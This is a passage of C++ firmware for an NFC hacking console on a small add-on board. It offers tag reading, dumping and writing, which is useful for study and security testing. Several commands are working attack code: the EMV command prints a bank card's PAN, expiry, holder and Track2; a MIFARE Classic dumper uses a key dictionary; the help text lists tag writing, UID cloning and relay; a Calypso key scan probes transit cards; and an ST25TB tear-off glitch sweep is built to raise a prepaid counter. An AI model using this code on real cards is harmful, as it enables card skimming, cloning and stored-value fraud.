//   -1 = no NFC HAT present      0 = HAT up but no tag on the reader      1 = tag read
// out <- the NDEF URI/text (ESL tags carry https://esl.nu/cf/<code>, the caller strips the path),
// or the UID hex as a fallback for a non-NDEF tag. Read-only: nfcv_restore_isoa + activate, no write.
int nfcReadTagCode(char* out, int outLen) {
  using namespace nfc_hat;
  if (outLen > 0) out[0] = 0;
  if (!nfc_open()) return -1;                 // no HAT on the SPI bus
  nfcv_restore_isoa();                        // clean ISO14443-A reader state (like the serial console)
  NfcCardInfo c = nfc_activate();
  if (!c.valid) return 0;                     // HAT up, waiting for a tag
  if (c.sak == 0x00) {                        // Ultralight / NTAG -> NDEF
    static uint8_t pages[64 * 4]; int np = ul_read_pages(pages, 64);
    if (np >= 5) { char ndef[160];
      if (parse_ndef(pages, np, ndef, sizeof ndef) > 0 && ndef[0]) {
        strncpy(out, ndef, outLen - 1); out[outLen - 1] = 0; return 1; } }
  }
  int w = 0; for (int i = 0; i < c.uid_len && w < outLen - 3; i++) w += snprintf(out + w, outLen - w, "%02X", c.uid[i]);
  return 1;
}

// Headless mini-PM3 HF serial console: a byte-exact port of V1 nfc_console
// (ino / nfc_calypso.h), driven entirely over the V2 nfc_hat primitives (via the
// v1_shim nfc_* aliases + the vendored calypso:: infrastructure above). Defined at
// evil:: scope so the kernel forward-declares and calls it without pulling this whole
// header. open() reconfigures the shared HAT SPI; safe because pollSerial is single-
// threaded in the menu loop (the Cap NFC module proves open() coexists with SD).
void nfcSerialConsole(const String& rawArgs) {
  using namespace nfc_hat;
  String a = rawArgs; a.trim();
  if (!nfc_opened) { if (!nfc_open()) { Serial.println("[nfc] no Cap NFC HAT"); return; } }

  if (a == "search") {
    Serial.println("== nfc search ==");
    NfcCardInfo c = nfc_activate();
    if (c.valid) {
      Serial.print("[A] UID "); for (int i = 0; i < c.uid_len; i++) Serial.printf("%02X", c.uid[i]);
      Serial.printf("  ATQA %04X  SAK %02X%s\n", c.atqa, c.sak, (c.sak & 0x20) ? " ISO-DEP" : "");
      if (c.sak & 0x20) { uint8_t rats[2] = {0xE0, 0x80}; int rl = 0; uint8_t* r = nfc_transceive(rats, 2, &rl, 50); if (r && rl > 0) calypso::dbg_hex("[A] ATS", r, rl); }
    } else Serial.println("[A] none");
    calypso::caly_isob_begin();
    uint8_t pupi[4], fsci = 8;
    if (calypso::dbg_reqb(pupi, &fsci)) Serial.printf("[B] PUPI %02X%02X%02X%02X  FSCI %d\n", pupi[0], pupi[1], pupi[2], pupi[3], fsci);
    else Serial.println("[B] none");
    calypso::caly_isob_end();
    uint8_t idm[8], pmm[8]; uint16_t sc = 0;
    if (felica_poll(idm, pmm, &sc)) {
      Serial.print("[F] IDm "); for (int i = 0; i < 8; i++) Serial.printf("%02X", idm[i]);
      Serial.print("  PMm "); for (int i = 0; i < 8; i++) Serial.printf("%02X", pmm[i]);
      if (sc) Serial.printf("  SC %04X", sc);
      Serial.println();
    }
    else Serial.println("[F] none");
    Serial.println("[V] ISO15693: stream-mode (not polled)");
    return;
  }

  if (a.startsWith("apdu b ")) { calypso::dbg_apdu_seq(a.substring(7)); nfcv_restore_isoa(); return; }

  if (a.startsWith("apdu a ")) {
    String list = a.substring(7);
    NfcCardInfo c = nfc_activate();
    if (!c.valid) { Serial.println("[A] no card"); return; }
    Serial.print("[A] UID "); for (int i = 0; i < c.uid_len; i++) Serial.printf("%02X", c.uid[i]); Serial.printf("  SAK %02X\n", c.sak);
    uint8_t rats[2] = {0xE0, 0x80}; int rl = 0; uint8_t* r = nfc_transceive(rats, 2, &rl, 50);
    if (r && rl > 0) calypso::dbg_hex("ATS", r, rl);
    nfc_i_block_num = 0;
    int i = 0, L = list.length();
    while (i < L) {
      while (i < L && list[i] == ' ') i++;
      int j = i; while (j < L && list[j] != ' ') j++;
      if (j > i) {
        uint8_t ap[280]; int n = calypso::dbg_parse_hex(list.substring(i, j), ap, sizeof(ap));
        if (n > 0) { calypso::dbg_hex("Tx", ap, n); int xl = 0; uint8_t* xr = nfc_transceive_apdu(ap, n, &xl, 1000); if (xr && xl >= 1) calypso::dbg_hex("Rx", xr, xl); else Serial.println("  Rx: (no resp)"); }
      }
      i = j;
    }
    return;
  }

  if (a.startsWith("raw")) {
    String s = a.substring(3); s.trim();
    char proto = 'a'; int to = 1000; String hex = "";
    if (s.indexOf("-p ") >= 0 || s.indexOf("-d ") >= 0) {         // flag form
      int p; if ((p = s.indexOf("-p ")) >= 0) proto = s[p + 3];
      if ((p = s.indexOf("-t ")) >= 0) to = s.substring(p + 3).toInt();
      if ((p = s.indexOf("-d ")) >= 0) hex = s.substring(p + 3);
    } else {                                                      // simple: raw a|b <hex>
      if (s.length() > 0) proto = s[0];
      int sp = s.indexOf(' '); if (sp >= 0) hex = s.substring(sp + 1);
    }
    uint8_t f[64]; int n = calypso::dbg_parse_hex(hex, f, sizeof(f));
    if (n < 1) { Serial.println("[nfc] raw: need -d <hex>"); return; }
    if (to <= 0) to = 1000;
    if (proto == 'v') { Serial.println("[nfc] raw v: ISO15693 stream-mode not supported"); return; }
    if (proto == 'b') calypso::caly_isob_begin();
    else if (proto == 'f') nfcv_set_mode(NFCV_MODE_FELICA, NFCV_RATE_212);
    else nfcv_restore_isoa();                                     // 'a'
    int rl = 0; uint8_t* r = nfc_transceive(f, n, &rl, to);       // HW appends CRC (TX_CRC)
    if (r && rl > 0) calypso::dbg_hex("Rx", r, rl); else Serial.println("  (no resp)");
    if (proto == 'b' || proto == 'f') nfcv_restore_isoa();
    return;
  }

  // ---- Calypso crypto recon (Type B, SELECT 1TIC.ICA first) ----
  if (a == "getchallenge") {
    calypso::caly_isob_begin();
    if (calypso::caly_open_1tic()) {
      uint8_t ap[5] = { 0x00, 0x84, 0x00, 0x00, 0x08 }; int rl = 0;
      uint8_t* r = nfc_transceive_apdu(ap, 5, &rl, 500);
      if (r && rl >= 2) calypso::dbg_hex("challenge", r, rl - 2); else Serial.println("  (no resp)");
    } else Serial.println("  no card / SELECT failed");
    calypso::caly_isob_end(); return;
  }
  if (a == "session") {
    calypso::caly_isob_begin();
    if (calypso::caly_open_1tic()) {
      uint8_t ap[9] = { 0x00, 0x8A, 0x0B, 0x41, 0x04, 0, 0, 0, 0 }; int rl = 0;  // OPEN SECURE SESSION k#1
      uint8_t* r = nfc_transceive_apdu(ap, 9, &rl, 500);
      if (r && rl >= 8) { calypso::dbg_hex("OPEN", r, rl);
        Serial.printf("  challenge=%02X%02X%02X%02X  KVC/ratif=%02X%02X%02X%02X (low bytes = session/ratif counter)\n",
          r[0], r[1], r[2], r[3], r[4], r[5], r[6], r[7]); }
      else Serial.println("  (no resp / short)");
    } else Serial.println("  no card / SELECT failed");
    calypso::caly_isob_end(); return;
  }
  if (a == "keyscan") {
    calypso::caly_isob_begin();
    int present = 0;
    for (int p = 0; p <= 0x1F; p++) {
      if (!calypso::caly_open_1tic()) { Serial.printf("  key P1=%02X (no card)\n", p); continue; }
      uint8_t ap[9] = { 0x00, 0x8A, (uint8_t)p, 0x00, 0x04, 0, 0, 0, 0 }; int rl = 0;
      uint8_t* r = nfc_transceive_apdu(ap, 9, &rl, 400);
      uint16_t sw = (r && rl >= 2) ? ((uint16_t)r[rl - 2] << 8 | r[rl - 1]) : 0;
      bool ok = (sw == 0x9000);
      if (ok) present++;
      if (ok || (p <= 4)) Serial.printf("  key P1=%02X SW=%04X%s\n", p, sw, ok ? "  <- present" : "");
    }
    Serial.printf("  -> %d key slot(s) present\n", present);
    calypso::caly_isob_end(); return;
  }
  if (a == "sv") {   // Stored-Value GET (this card has no e-purse -> expect error)
    calypso::caly_isob_begin();
    if (calypso::caly_open_1tic()) {
      uint8_t ap[5] = { 0x00, 0x7C, 0x00, 0x01, 0x00 }; int rl = 0;
      uint8_t* r = nfc_transceive_apdu(ap, 5, &rl, 500);
      if (r && rl >= 1) calypso::dbg_hex("SV GET", r, rl); else Serial.println("  (no resp)");
    } else Serial.println("  no card / SELECT failed");
    calypso::caly_isob_end(); return;
  }
  if (a == "dump" || a == "dump sd") {
    calypso::caly_isob_begin();
    calypso::dbg_dump_all();     // (SD export: see `nfcb`/screen `s`; serial dump here)
    calypso::caly_isob_end(); return;
  }

  if (a.startsWith("reg ")) {
    String s = a.substring(4); s.trim();
    int sp1 = s.indexOf(' ');
    String op = (sp1 < 0) ? s : s.substring(0, sp1);
    String rest = (sp1 < 0) ? String("") : s.substring(sp1 + 1); rest.trim();
    int sp2 = rest.indexOf(' ');
    String addrS = (sp2 < 0) ? rest : rest.substring(0, sp2);
    String valS  = (sp2 < 0) ? String("") : rest.substring(sp2 + 1);
    uint8_t addr = (uint8_t)strtol(addrS.c_str(), nullptr, 16);
    bool spaceB = (op == "rb" || op == "wb");
    bool write  = (op == "w" || op == "wb");
    if (write) { uint8_t v = (uint8_t)strtol(valS.c_str(), nullptr, 16); if (spaceB) nfc_wr_b(addr, v); else nfc_wr(addr, v); Serial.printf("reg %s %02X <- %02X\n", spaceB ? "B" : "A", addr, v); }
    else { uint8_t v = spaceB ? nfc_rr_b(addr) : nfc_rr(addr); Serial.printf("reg %s %02X = %02X\n", spaceB ? "B" : "A", addr, v); }
    return;
  }

  if (a == "field on")  { nfc_wr(NFC_OP_CTRL, 0xC8); nfc_cmd(NFC_CMD_FIELD_ON); Serial.println("field ON"); return; }
  if (a == "field off") { nfc_wr(NFC_OP_CTRL, 0xC0); Serial.println("field OFF"); return; }

  // ---- generic Type-A read: UID / ATQA / SAK / ATS + type guess ----
  if (a == "read") {
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid) { Serial.println("  no Type-A card"); return; }
    Serial.print("  UID "); for (int i = 0; i < c.uid_len; i++) Serial.printf("%02X", c.uid[i]);
    Serial.printf("  ATQA %04X  SAK %02X\n", c.atqa, c.sak);
    const char* t = "unknown";
    switch (c.sak) {
      case 0x08: t = "MIFARE Classic 1K"; break;   case 0x18: t = "MIFARE Classic 4K"; break;
      case 0x09: t = "MIFARE Mini"; break;         case 0x00: t = "Ultralight / NTAG"; break;
      case 0x20: t = "ISO-DEP (DESFire/EMV/JCOP)"; break; case 0x28: t = "ISO-DEP (JCOP)"; break;
    }
    Serial.printf("  type: %s\n", t);
    if (c.sak & 0x20) { uint8_t rats[2] = {0xE0, 0x80}; int rl = 0; uint8_t* r = nfc_transceive(rats, 2, &rl, 50); if (r && rl > 0) calypso::dbg_hex("  ATS", r, rl); }
    return;
  }

  // ---- MIFARE Classic dump (Crypto1, default/SD key dictionary) ----
  if (a == "mfc") {
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid) { Serial.println("  no Type-A card"); return; }
    if (!(c.sak == 0x08 || c.sak == 0x18 || c.sak == 0x09))
      Serial.printf("  (SAK %02X not a classic MIFARE; trying anyway)\n", c.sak);
    uint8_t (*blk)[16] = (uint8_t(*)[16])malloc(256 * 16);   // heap, not 4 KB static at boot
    if (!blk) { Serial.println("  OOM"); return; }
    int nb = consoleMifareReadAll(c, blk, 256);
    if (nb <= 0) { Serial.println("  no blocks read (keys unknown?)"); free(blk); return; }
    Serial.printf("  %d blocks:\n", nb);
    for (int b = 0; b < nb; b++) {
      Serial.printf("  blk %3d:", b);
      for (int i = 0; i < 16; i++) Serial.printf(" %02X", blk[b][i]);
      Serial.println();
    }
    free(blk);
    return;
  }

  // ---- EMV (contactless bank card) read, Type A ----
  if (a == "emv") {
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid || !(c.sak & 0x20)) { Serial.println("  no ISO-DEP Type-A card"); return; }
    uint8_t rats[2] = { 0xE0, 0x80 }; int rl = 0; nfc_transceive(rats, 2, &rl, 50);
    EmvCard e = nfc_read_emv();
    if (!e.valid) { Serial.println("  EMV: no valid card data"); return; }
    Serial.printf("  App: %s (%s)\n", e.app_label, e.card_type);
    Serial.printf("  PAN: %s  seq %u\n", e.pan, e.pan_seq);
    Serial.printf("  Expiry: %s  Effective: %s\n", e.expiry, e.effective);
    if (e.holder[0]) Serial.printf("  Holder: %s\n", e.holder);
    Serial.printf("  AID: %s  Country %04X  Currency %04X\n", e.aid_hex, e.country_code, e.currency_code);
    if (e.track2[0]) Serial.printf("  Track2: %s\n", e.track2);
    Serial.printf("  ATC: %u  PINtries: %u\n", e.atc, e.pin_tries);
    return;
  }

  // ---- Ultralight / NTAG page dump, Type A ----
  if (a == "ul") {
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid) { Serial.println("  no Type-A card"); return; }
    Serial.print("  UID "); for (int i = 0; i < c.uid_len; i++) Serial.printf("%02X", c.uid[i]);
    Serial.printf("  SAK %02X\n", c.sak);
    static uint8_t pages[64 * 4]; int np = ul_read_pages(pages, 64);
    if (np <= 0) { Serial.println("  not Ultralight/NTAG (no pages)"); return; }
    Serial.printf("  %d pages:\n", np);
    for (int p = 0; p < np; p++)
      Serial.printf("  p%02d: %02X %02X %02X %02X\n", p, pages[p*4], pages[p*4+1], pages[p*4+2], pages[p*4+3]);
    return;
  }

  // ---- DESFire (EV1/2/3) enumeration, Type A ISO-DEP ----
  if (a == "desfire") {
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid || !(c.sak & 0x20)) { Serial.println("  no ISO-DEP Type-A card"); return; }
    uint8_t rats[2] = { 0xE0, 0x80 }; int rl = 0; nfc_transceive(rats, 2, &rl, 50);
    nfc_i_block_num = 0;
    uint8_t ver[28]; int vn = df_get_version(ver);
    if (vn > 0) calypso::dbg_hex("VERSION", ver, vn); else { Serial.println("  not a DESFire"); return; }
    uint8_t aids[81]; int an = df_get_app_ids(aids, sizeof(aids));   // V2 df_get_app_ids returns AID COUNT
    if (an <= 0) { Serial.println("  no apps"); return; }
    Serial.printf("  %d app(s):\n", an);
    for (int i = 0; i < an; i++) {
      uint8_t aid[3] = { aids[i*3], aids[i*3+1], aids[i*3+2] };
      Serial.printf("  AID %02X%02X%02X\n", aid[2], aid[1], aid[0]);
      if (df_select_app(aid) >= 0) {
        uint8_t fids[32]; int fn = df_get_file_ids(fids, sizeof(fids));
        for (int f = 0; f < fn; f++) Serial.printf("    file %02X\n", fids[f]);
      }
    }
    return;
  }

  // ---- ST25TB / SRI / SRIX memory tag (ISO-B, NOT ISO-DEP) ----
  if (a == "st25tb" || a == "sri") {
    Serial.println("  (read-only; full R/W module: 'st25 read|write|restore|tear')");
    calypso::caly_isob_begin();            // ISO-B 106 + field on
    int rl = 0;
    uint8_t ini[2] = { 0x06, 0x00 };       // Initiate
    uint8_t* r = nfc_transceive(ini, 2, &rl, 60);
    if (!r || rl < 1) { Serial.println("  no ST25TB (no Initiate response)"); calypso::caly_isob_end(); return; }
    uint8_t chip = r[0];
    Serial.printf("  Chip_ID %02X\n", chip);
    uint8_t sel[2] = { 0x0E, chip };       // Select(chip_id)
    r = nfc_transceive(sel, 2, &rl, 60);
    if (!r || rl < 1) { Serial.println("  Select failed"); calypso::caly_isob_end(); return; }
    uint8_t guid[1] = { 0x0B };            // Get_UID
    r = nfc_transceive(guid, 1, &rl, 60);
    if (r && rl >= 8) { Serial.print("  UID "); for (int i = 0; i < 8; i++) Serial.printf("%02X", r[i]); Serial.println(); }
    for (int b = 0; b < 128; b++) {        // Read_Block 0.. (stops at end of memory)
      uint8_t rd[2] = { 0x08, (uint8_t)b };
      r = nfc_transceive(rd, 2, &rl, 60);
      if (!r || rl < 4) break;
      Serial.printf("  blk %3d: %02X %02X %02X %02X\n", b, r[0], r[1], r[2], r[3]);
    }
    uint8_t rsys[2] = { 0x08, 0xFF };      // system/OTP block
    r = nfc_transceive(rsys, 2, &rl, 60);
    if (r && rl >= 4) Serial.printf("  sys FF : %02X %02X %02X %02X\n", r[0], r[1], r[2], r[3]);
    uint8_t comp[1] = { 0x0F }; nfc_transceive(comp, 1, &rl, 30);   // Completion
    calypso::caly_isob_end();
    return;
  }

  // ---- MIFARE Classic write one block (auth + encrypted write) ----
  if (a.startsWith("write ")) {
    String s = a.substring(6); s.trim();
    int sp1 = s.indexOf(' ');
    int sp2 = sp1 < 0 ? -1 : s.indexOf(' ', sp1 + 1);
    if (sp1 < 0 || sp2 < 0) { Serial.println("  usage: write <blk> <keyA12hex> <data32hex> [b]"); return; }
    int blk = s.substring(0, sp1).toInt();
    String keyhex = s.substring(sp1 + 1, sp2);
    String tail = s.substring(sp2 + 1); tail.trim();
    int sp3 = tail.indexOf(' ');
    String datahex = sp3 < 0 ? tail : tail.substring(0, sp3);
    bool keyB = (sp3 >= 0 && tail.substring(sp3 + 1).indexOf('b') >= 0);
    uint8_t key[6], data[16];
    if (calypso::dbg_parse_hex(keyhex, key, 6) != 6) { Serial.println("  key must be 12 hex"); return; }
    if (calypso::dbg_parse_hex(datahex, data, 16) != 16) { Serial.println("  data must be 32 hex (16 bytes)"); return; }
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid) { Serial.println("  no Type-A card"); return; }
    if (!nfc_mifare_auth_crypto1_cmd(c, (uint8_t)blk, key, keyB ? 0x61 : 0x60)) {
      Serial.printf("  auth blk %d key%c FAIL\n", blk, keyB ? 'B' : 'A'); return;
    }
    bool ok = nfc_mifare_write_block((uint8_t)blk, data);
    Serial.printf("  write blk %d (key%c): %s\n", blk, keyB ? 'B' : 'A', ok ? "OK" : "FAIL");
    return;
  }

  // ---- Ultralight / NTAG write one page ----
  if (a.startsWith("wrul ")) {
    String s = a.substring(5); s.trim();
    int sp = s.indexOf(' ');
    if (sp < 0) { Serial.println("  usage: wrul <page> <data8hex>"); return; }
    int page = s.substring(0, sp).toInt();
    uint8_t d[4];
    if (calypso::dbg_parse_hex(s.substring(sp + 1), d, 4) != 4) { Serial.println("  data must be 8 hex (4 bytes)"); return; }
    nfcv_restore_isoa();
    NfcCardInfo c = nfc_activate();
    if (!c.valid) { Serial.println("  no Type-A card"); return; }
    bool ok = ul_write((uint8_t)page, d);
    Serial.printf("  wrul p%d: %s\n", page, ok ? "OK" : "FAIL");
    return;
  }

  // ---- ISO15693 read single block (V1 nfcv_iso15693_read_block) ----
  if (a.startsWith("r15")) {
    String s = a.substring(3); s.trim();
    if (s.length() == 0) { Serial.println("  usage: r15 <blk>"); return; }
    int blk = s.toInt();
    nfcv15_mode_on();
    uint8_t out[32]; int n = 0;
    { uint8_t cc[3] = {0x02, 0x20, (uint8_t)blk}; uint8_t resp[40];
      int rn = nfcv15_xcv(cc, 3, resp, sizeof(resp), 25);
      if (rn >= 2 && !(resp[0] & 0x01)) { int bl = rn - 1; if (bl > (int)sizeof(out)) bl = sizeof(out); memcpy(out, resp + 1, bl); n = bl; } }
    nfcv_restore_isoa();
    if (n <= 0) { Serial.printf("  r15 blk %d: no tag / error\n", blk); return; }
    Serial.printf("  r15 blk %d:", blk); for (int i = 0; i < n; i++) Serial.printf(" %02X", out[i]); Serial.println();
    return;
  }

  // ---- ISO15693 write single block (V1 nfcv_iso15693_write_block) ----
  if (a.startsWith("w15 ")) {
    String s = a.substring(4); s.trim();
    int sp = s.indexOf(' ');
    if (sp < 0) { Serial.println("  usage: w15 <blk> <data hex>"); return; }
    int blk = s.substring(0, sp).toInt();
    uint8_t d[32]; int dl = calypso::dbg_parse_hex(s.substring(sp + 1), d, sizeof(d));
    if (dl < 1) { Serial.println("  need hex data (block size, usually 4 bytes)"); return; }
    nfcv15_mode_on();
    bool ok = false;
    { uint8_t cc[4 + 32]; int ci = 0; cc[ci++] = 0x42; cc[ci++] = 0x21; cc[ci++] = (uint8_t)blk;
      for (int i = 0; i < dl && i < 32; i++) cc[ci++] = d[i];
      uint8_t resp[8]; int rn = nfcv15_xcv(cc, ci, resp, sizeof(resp), 40);
      ok = (rn >= 1 && (resp[0] & 0x01) == 0); }
    nfcv_restore_isoa();
    Serial.printf("  w15 blk %d (%dB): %s\n", blk, dl, ok ? "OK" : "FAIL");
    return;
  }

  Serial.println("nfc console (mini-PM3 HF):");
  Serial.println("  search                         A/B/F/V detect + IDs");
  Serial.println("  apdu a|b <hex> [<hex>..]       ISO-DEP (A=RATS, B=ATTRIB) + I-blocks");
  Serial.println("  raw -p a|b|f -t <ms> -d <hex>  raw frame (HW CRC); or: raw a|b <hex>");
  Serial.println("  reg r|w|rb|wb <addr> [val]     ST25R3916 peek/poke (b=space B)");
  Serial.println("  field on|off                   RF field");
  Serial.println("  getchallenge | session | keyscan | sv   Calypso crypto recon");
  Serial.println("  dump                           full Calypso file enum");
  Serial.println("  read                           Type-A UID/ATQA/SAK/ATS + type");
  Serial.println("  mfc                            MIFARE Classic dump (Crypto1 dict)");
  Serial.println("  emv                            EMV bank card (PAN/exp/holder/track2)");
  Serial.println("  ul                             Ultralight/NTAG page dump");
  Serial.println("  desfire                        DESFire version + app/file enum");
  Serial.println("  st25tb                         ST25TB/SRI/SRIX memory tag dump");
  Serial.println("  -- WRITE (needs a writable or 'magic' tag) --");
  Serial.println("  write <blk> <keyA12hex> <data32hex> [b]  MIFARE Classic: put 16 bytes in one block");
  Serial.println("                                 ex: write 4 FFFFFFFFFFFF 00112233...  (add 'b' to use key B)");
  Serial.println("  wrul <page> <data8hex>         Ultralight/NTAG: put 4 bytes in one page (ex: wrul 4 DEADBEEF)");
  Serial.println("  r15 <blk> / w15 <blk> <hex>    ISO15693 tag: read / write one memory block");
  Serial.println("  interactive (screen Cap NFC): amiibo emul/clone, mfkey, write/clone UID");
  Serial.println("  relay (serial): relayb / relaylog [clear] / relaystop / vcard / tag");
}

// Headless ST25TB console (V1 st25tb_console): read / save / write / restore. ST25TB is a
// Type-B memory card (no crypto); reuses the vendor st25_* helpers. Type-B bring-up first.
void st25SerialConsole(const String& rawArgs) {
  using namespace nfc_hat;
  using namespace nfc_hat::st25tb;            // Dump, st25_dump/save/load/restore/write_block
  static bool s_opened = false;
  if (!s_opened) { if (!open()) { Serial.println("[st25] no Cap NFC HAT"); return; } s_opened = true; }
  String a = rawArgs; a.trim();
  calypso::caly_isob_begin();                 // ST25TB is ISO14443-B
  if (a == "read" || a == "save") {
    Dump d;
    if (!st25_dump(d) || !d.ok) { Serial.println("[st25] no ST25TB / read fail"); nfcv_restore_isoa(); return; }
    Serial.print("[st25] UID "); for (int i=0;i<8;i++) Serial.printf("%02X", d.uid[i]);
    Serial.printf("  chip %02X  blocks %d\n", d.chip, d.nblk);
    for (int b=0;b<d.nblk;b++) { Serial.printf("  %02d: ", b); for(int i=0;i<4;i++) Serial.printf("%02X", d.blk[b][i]); Serial.println(); }
    if (d.have_sys) { Serial.print("  SYS: "); for(int i=0;i<4;i++) Serial.printf("%02X", d.sys[i]); Serial.println(); }
    if (a == "save") { char path[80]; if (st25_save(d, path, sizeof path)) Serial.printf("[st25] saved -> %s\n", path); else Serial.println("[st25] save fail"); }
    nfcv_restore_isoa(); return;
  }
  if (a.startsWith("write ")) {               // write <blk> <hh hh hh hh>
    String s = a.substring(6); s.trim();
    int sp = s.indexOf(' '); if (sp < 0) { Serial.println("usage: st25 write <blk> <hh hh hh hh>"); nfcv_restore_isoa(); return; }
    int blk = s.substring(0, sp).toInt(); String hex = s.substring(sp+1);
    uint8_t d4[4]; int n = 0; for (int i=0;i+1<(int)hex.length() && n<4;) { while(i<(int)hex.length()&&hex[i]==' ')i++;
      auto hv=[](char c)->int{ if(c>='0'&&c<='9')return c-'0'; c|=0x20; if(c>='a'&&c<='f')return c-'a'+10; return -1; };
      int hi=hv(hex[i]), lo=hv(hex[i+1]); if(hi<0||lo<0)break; d4[n++]=(uint8_t)((hi<<4)|lo); i+=2; }
    if (n != 4) { Serial.println("[st25] need 4 bytes"); nfcv_restore_isoa(); return; }
    Serial.printf("[st25] write blk %d: %s\n", blk, st25_write_block((uint8_t)blk, d4) ? "OK" : "FAIL");
    nfcv_restore_isoa(); return;
  }
  if (a.startsWith("restore ")) {
    String path = a.substring(8); path.trim();
    Dump d; if (!st25_load(path.c_str(), d)) { Serial.println("[st25] load fail"); nfcv_restore_isoa(); return; }
    int nok=0, nfail=0; st25_restore(d, -1, -1, &nok, &nfail);
    Serial.printf("[st25] restore: %d ok, %d fail\n", nok, nfail);
    nfcv_restore_isoa(); return;
  }
  if (a.startsWith("tear")) {
    // tear [blk] [from_us] [to_us] [step_us] [tries] — anti-tearing glitch sweep,
    // byte-exact V1 st25tb_console tear branch (count-down counter recharge PoC).
    String rest = a.substring(4); rest.trim();
    long args[5] = { 5, 100, 3000, 100, 3 }; int na = 0, pos = 0;
    while (na < 5 && pos < (int)rest.length()) {
      while (pos < (int)rest.length() && rest[pos] == ' ') pos++;
      int sp2 = rest.indexOf(' ', pos); if (sp2 < 0) sp2 = rest.length();
      if (sp2 > pos) args[na++] = rest.substring(pos, sp2).toInt();
      pos = sp2 + 1;
    }
    uint8_t blk = (uint8_t)args[0]; uint32_t from = args[1], to = args[2], step = args[3] < 1 ? 50 : args[3]; int tries = args[4] < 1 ? 1 : args[4];
    uint8_t orig[4], chip;
    if (st25_select(&chip) <= 0) { Serial.println("  no card"); }
    else {
      st25_read_block(blk, orig); st25_completion();
      uint32_t oLE = st25_u32le(orig), oBE = st25_u32be(orig);
      Serial.printf("  tear blk%u orig %02X%02X%02X%02X (LE=%lu BE=%lu)\n", blk, orig[0], orig[1], orig[2], orig[3], (unsigned long)oLE, (unsigned long)oBE);
      Serial.printf("  WARNING: this can DECREMENT/corrupt the counter (count-down). sweep %lu..%lu us step %lu x%d\n", (unsigned long)from, (unsigned long)to, (unsigned long)step, tries);
      bool hit = false;
      for (uint32_t du = from; du <= to && !hit; du += step) {
        for (int t = 0; t < tries && !hit; t++) {
          uint8_t out[4];
          if (!st25_tear_once(blk, orig, du, out)) { Serial.printf("  %5lu us: (no card)\n", (unsigned long)du); continue; }
          uint32_t LE = st25_u32le(out), BE = st25_u32be(out);
          bool changed = memcmp(out, orig, 4) != 0;
          bool higher = (LE > oLE) || (BE > oBE);
          Serial.printf("  %5lu us: %02X%02X%02X%02X%s%s\n", (unsigned long)du, out[0], out[1], out[2], out[3], changed ? " CHANGED" : "", higher ? "  <= HIGHER!" : "");
          if (higher) { Serial.println("  >>> counter INCREASED (tear-off hit). stopping."); hit = true; }
          else if (changed) { memcpy(orig, out, 4); oLE = LE; oBE = BE; }   // track drift so next write stays a clean no-op
        }
      }
      if (!hit) Serial.println("  no increase in this window (try finer step / other range)");
    }
    nfcv_restore_isoa(); return;
  }
  nfcv_restore_isoa();
  Serial.println("[st25] cmds: read | save | write <blk> <hh hh hh hh> | restore <path> | tear [blk f t s n]");
}

// Headless Calypso / ISO-14443-B layer-4 probe battery (V1 calypso_serial_debug,
// the `nfcb` command): a byte-exact port driving the vendored calypso:: harness.
//   nfcb           experiment/strategy battery + register dump
//   nfcb reg       ST25R3916 NFC-B analog register dump
//   nfcb dump      full Calypso file-tree enumeration (serial)
//   nfcb decode    decode Environment/Events/Contracts + save SD report
//   nfcb apdu <hex...>   activate then send each hex token as an ISO-DEP I-block
//   nfcb scan      ATTRIB/I-block activation experiments (P1..P7)
//   nfcb <hex>     activate then transceive one raw frame (HW CRC-B)
void calypsoSerialConsole(const String& rawArgs) {
  using namespace nfc_hat;
  String a = rawArgs; a.trim();
  if (!nfc_opened) { if (!nfc_open()) { Serial.println("[nfcb] no Cap NFC HAT"); return; } }

  calypso::caly_isob_begin();     // enter ISO-B mode + NFC-B analog config
  Serial.println("== nfcb: ISO-14443-B layer-4 probe ==");
  calypso::dbg_regs();

  static const uint8_t RNAK0[] = { 0xB2 };                 // R(NAK), block 0
  static const uint8_t RNAK1[] = { 0xB3 };                 // R(NAK), block 1
  static const uint8_t SEL_02[] = { 0x02, 0x00,0xA4,0x04,0x00,0x08, 0x31,0x54,0x49,0x43,0x2E,0x49,0x43,0x41, 0x00 };
  static const uint8_t SEL_03[] = { 0x03, 0x00,0xA4,0x04,0x00,0x08, 0x31,0x54,0x49,0x43,0x2E,0x49,0x43,0x41, 0x00 };
  static const uint8_t SEL_CID[]= { 0x0A, 0x00, 0x00,0xA4,0x04,0x00,0x08, 0x31,0x54,0x49,0x43,0x2E,0x49,0x43,0x41, 0x00 };
  static const uint8_t SEL_MF[] = { 0x02, 0x00,0xA4,0x00,0x00,0x00 };

  if (a.length() == 0) {
    calypso::dbg_strategies();
  } else if (a == "dump") {
    calypso::dbg_dump_all();
  } else if (a == "decode") {
    calypso::dbg_decode();
  } else if (a.startsWith("apdu ")) {
    calypso::dbg_apdu_seq(a.substring(5));
  } else if (a == "scan") {
    using namespace calypso;
    dbg_experiment("P1: R(NAK) block0 (0xB2) -> expect R(ACK ~A2/A3)", 0x00, 0xFF, 0x01, 0x00, 10, RNAK0, sizeof(RNAK0), 600);
    dbg_experiment("P2: R(NAK) block1 (0xB3)",                          0x00, 0xFF, 0x01, 0x00, 10, RNAK1, sizeof(RNAK1), 600);
    dbg_experiment("P3: SELECT PCB02, d10, to600",                      0x00, 0xFF, 0x01, 0x00, 10, SEL_02, sizeof(SEL_02), 600);
    dbg_experiment("P4: SELECT PCB02, d100, to2000",                    0x00, 0xFF, 0x01, 0x00, 100, SEL_02, sizeof(SEL_02), 2000);
    dbg_experiment("P5: SELECT PCB03 (block#1)",                        0x00, 0xFF, 0x01, 0x00, 10, SEL_03, sizeof(SEL_03), 600);
    dbg_experiment("P6: SELECT with CID (PCB0A+00)",                    0x00, 0xFF, 0x01, 0x00, 10, SEL_CID, sizeof(SEL_CID), 600);
    dbg_experiment("P7: SELECT MF (00A4000000)",                        0x00, 0xFF, 0x01, 0x00, 10, SEL_MF, sizeof(SEL_MF), 600);
  } else if (a == "reg") {
    calypso::dbg_regs();
  } else {
    // raw frame mode: activate then send the given bytes
    uint8_t frame[64];
    int flen = calypso::dbg_parse_hex(a, frame, sizeof(frame));
